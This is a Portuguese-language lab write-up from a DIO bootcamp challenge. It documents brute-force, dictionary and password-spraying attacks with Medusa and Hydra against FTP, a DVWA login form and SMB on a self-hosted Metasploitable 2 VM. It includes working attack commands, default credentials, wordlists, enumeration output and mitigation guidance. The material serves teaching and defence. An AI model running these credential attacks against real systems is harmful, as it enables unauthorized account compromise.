# Desafio DIO — Estudo de força bruta com Medusa e Kali Linux

<img src="https://flagcdn.com/w20/br.png" width="16" height="11" alt="BR"> **PT** &nbsp;·&nbsp; <img src="https://flagcdn.com/w20/gb.png" width="16" height="11" alt="GB"> [EN-GB](README.en.md)

Estudo de força bruta em laboratório próprio com duas VMs em rede Host-Only: Kali Linux (atacante) e Metasploitable 2 (alvo). O trabalho cobre FTP, DVWA (web) e SMB, com conceitos, comandos, evidências de execução e medidas de mitigação.

> Conteúdo educacional, executado em VMs próprias sem acesso a sistemas de terceiros. Não use estas técnicas sem autorização por escrito.

## Ambiente

| VM | Papel | IP |
|---|---|---|
| Kali Linux | Atacante | 192.168.56.101 |
| Metasploitable 2 | Alvo | 192.168.56.102 |

Rede Host-Only do VirtualBox (`vboxnet0`). A Kali recebeu um segundo adaptador em modo NAT apenas para acesso à internet (push ao GitHub, atualizações). Todos os comandos abaixo foram executados no Kali, salvo indicação em contrário.

Credenciais padrão do laboratório, usadas para reprodução:

| Sistema / Serviço | Usuário | Senha |
|---|---|---|
| Kali (imagens recentes) | kali | kali |
| Metasploitable 2 (SO, FTP, SMB) | msfadmin | msfadmin |
| DVWA | admin | password |
| DVWA | gordonb | abc123 |
| DVWA | 1337 | charley |
| Tomcat | tomcat | tomcat |

## Conceitos

Três estratégias comuns em testes de credencial:

- **Brute force**: testa todas as combinações possíveis. Cobertura total, mas lento e ruidoso.
- **Dictionary attack**: testa senhas de uma wordlist. Eficaz contra senhas fracas; depende da qualidade da lista.
- **Password spraying**: testa uma senha contra muitos usuários. Evita lockout de conta (que normalmente conta falhas por usuário, não por IP); taxa de acerto baixa por rodada.

Medusa é um framework de login paralelo, semelhante ao Hydra e ao Ncrack. Flags usadas neste estudo:

| Flag | Significado |
|---|---|
| `-h` | host alvo |
| `-U` / `-u` | arquivo de usuários / usuário único |
| `-P` / `-p` | arquivo de senhas / senha única |
| `-M` | módulo (`ftp`, `smbnt`, `web-form`, `ssh`, `mysql`, ...) |
| `-t` | número de threads |
| `-f` | para na primeira credencial válida |
| `-O` | arquivo de log (letra O, não zero) |
| `-m` | parâmetros específicos do módulo |

Ciclo seguido nos três cenários: reconhecimento (nmap), enumeração (enum4linux, rpcclient), exploração (medusa / hydra), validação (login real) e documentação (logs, prints).

## Wordlists

Arquivos em `wordlists/`:

- `users.txt` (12 linhas): admin, msfadmin, user, service, root, guest, test, dvwa, gordonb, pablo, smithy, 1337
- `pass.txt` (12 linhas): 123456, password, admin, msfadmin, user, letmein, abc123, charley, qwerty, 12345678, root, toor
- `pass_dvwa.txt` (6 linhas): password, abc123, charley, letmein, admin, 123456

As listas são curtas de propósito. O objetivo foi entender o mecanismo, não quebrar senha real. Em auditoria real a wordlist costuma ser construída com OSINT (nome da empresa, datas, padrões), o que é mais eficaz que listas genéricas gigantes.

## Cenário 1 — FTP

Reconhecimento:

```bash
nmap -p 21 -sV 192.168.56.102
```

Resultado: `21/tcp open ftp vsftpd 2.3.4`. O `vsftpd 2.3.4` tem backdoor conhecido (CVE-2011-2523), o que reforça o cuidado de não expor banner de versão.

Ataque com dicionário (12 × 12 = 144 tentativas):

```bash
cd ~/desafio-dio
medusa -h 192.168.56.102 \
  -U wordlists/users.txt \
  -P wordlists/pass.txt \
  -M ftp -t 4 -f \
  -O logs/ftp_attack.log
```

Saída:

```text
2026-12-20 17:38:20 ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

Validação com login real:

```bash
ftp 192.168.56.102
# Name: msfadmin
# Password: msfadmin
# ftp> ls
# ftp> pwd
# ftp> quit
```

Saída:

```text
230 Login successful.
ftp> ls
drwxr-xr-x    6 1000     1000         4096 Apr 28  2010 vulnerable
ftp> pwd
Remote directory: /home/msfadmin
ftp> quit
221 Goodbye.
```

Prints: `images/01-ftp-medusa.png`, `images/02-ftp-login.png`.

## Cenário 2 — DVWA (web)

O formulário de login usa POST para `/dvwa/login.php` com os campos `username`, `password` e `Login`. Retorna 200.

```bash
curl -s -o /dev/null -w "%{http_code}\n" http://192.168.56.102/dvwa/login.php
```

Tentativa com o módulo `web-form` do Medusa. Os parâmetros corretos foram vistos com `medusa -M web-form -q`:

```bash
medusa -h 192.168.56.102 -u admin \
  -P wordlists/pass_dvwa.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"post?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" \
  -t 4 -f -O logs/dvwa_attack.log
```

Todas as tentativas retornaram:

```text
ERROR: The answer was NOT successfully received, understood, and accepted while trying admin password: error code 302
```

O DVWA responde com 302 após o login. O módulo `web-form` do Medusa 2.3 só aceita 200 OK e não verifica o corpo em respostas 3xx, então não consegue distinguir acerto de erro. Tentei também com `DENY-SIGNAL` diferente (`Username or password incorrect`) e o 302 persistiu.

Fallback com Hydra, que segue redirect e valida pelo corpo da resposta:

```bash
hydra -l admin -P wordlists/pass_dvwa.txt 192.168.56.102 \
  http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

Saída:

```text
[80][http-post-form] host: 192.168.56.102   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
```

Validação: login manual em `http://192.168.56.102/dvwa/` com `admin` / `password`, dashboard carregado.

Print: `images/03-dvwa-dashboard.png`.

## Cenário 3 — SMB

Enumeração de usuários:

```bash
enum4linux -U 192.168.56.102 | tee logs/smb_users_enum.log
```

34 usuários listados, incluindo contas padrão e de serviço:

```text
user:[msfadmin] rid:[0xbb8]
user:[user] rid:[0xbba]
user:[service] rid:[0xbbc]
user:[root] rid:[0x3e8]
user:[postgres] rid:[0x4c0]
user:[tomcat55] rid:[0x4c4]
...
```

Print: `images/04-smb-enum.png`.

Password spraying (uma senha contra todos os usuários da lista):

```bash
medusa -h 192.168.56.102 \
  -U wordlists/users.txt \
  -p msfadmin \
  -M smbnt -t 2 \
  -O logs/smb_spray.log
```

Saída:

```text
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

O retorno `ADMIN$ - Access Allowed` indica acesso administrativo ao share.

Print: `images/05-smb-spray.png`.

Validação com smbclient:

```bash
smbclient -L //192.168.56.102 -U msfadmin%msfadmin
```

Saída:

```text
Sharename       Type      Comment
print$          Disk      Printer Drivers
tmp             Disk      oh noes!
opt             Disk
IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
msfadmin        Disk      Home Directories
```

Print: `images/06-smb-shares.png`.

## Evidências

- `images/01-ftp-medusa.png`
- `images/02-ftp-login.png`
- `images/03-dvwa-dashboard.png`
- `images/04-smb-enum.png`
- `images/05-smb-spray.png`
- `images/06-smb-shares.png`

Logs em `logs/` (`ftp_attack.log`, `dvwa_attack.log`, `smb_users_enum.log`, `smb_spray.log`).

## Mitigação

**FTP**
- substituir por SFTP ou FTPS (FTP envia senha em texto claro)
- desabilitar login anônimo e remover contas padrão (`msfadmin` não deve existir em produção)
- fail2ban e limite de tentativas por IP
- restringir acesso por firewall
- política de senha forte e MFA

**Web (DVWA e similares)**
- rate limiting por IP e por conta
- CAPTCHA após N falhas
- account lockout temporário
- mensagens de erro genéricas (não revelar se o usuário existe)
- MFA, senhas fortes, WAF
- logs de auditoria e alertas para padrões de falha

**SMB**
- desabilitar SMBv1
- restringir portas 445/139 por firewall
- desabilitar contas guest e padrão
- account lockout no domínio/Samba
- monitorar evento 4625 (falha de logon)
- segmentação de rede; SMB não deve ser exposto à internet

**Gerais**
- princípio do menor privilégio
- segmentação de rede, IDS/IPS
- testes de penetração periódicos
- não usar senha igual ao nome de usuário (causa da maioria dos acertos neste laboratório)

## Nota final

Os três cenários foram validados com login real, não apenas com o log da ferramenta. As saídas estão em `images/` e `logs/`. O ponto que mais deu trabalho foi o 302 do DVWA com o `web-form` do Medusa, que exigiu trocar para o Hydra.

## Referências

- Medusa — Kali Tools: https://www.kali.org/tools/medusa/
- Medusa — documentação oficial: http://www.foofus.net/jmk/medusa/medusa.html
- Hydra — Kali Tools: https://www.kali.org/tools/hydra/
- DVWA: https://github.com/digininja/DVWA
- Metasploitable 2: https://sourceforge.net/projects/metasploitable/
- Nmap — manual: https://nmap.org/book/man.html
- enum4linux — Kali Tools: https://www.kali.org/tools/enum4linux/
- OWASP Authentication Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html
- CVE-2011-2523: https://nvd.nist.gov/vuln/detail/CVE-2011-2523
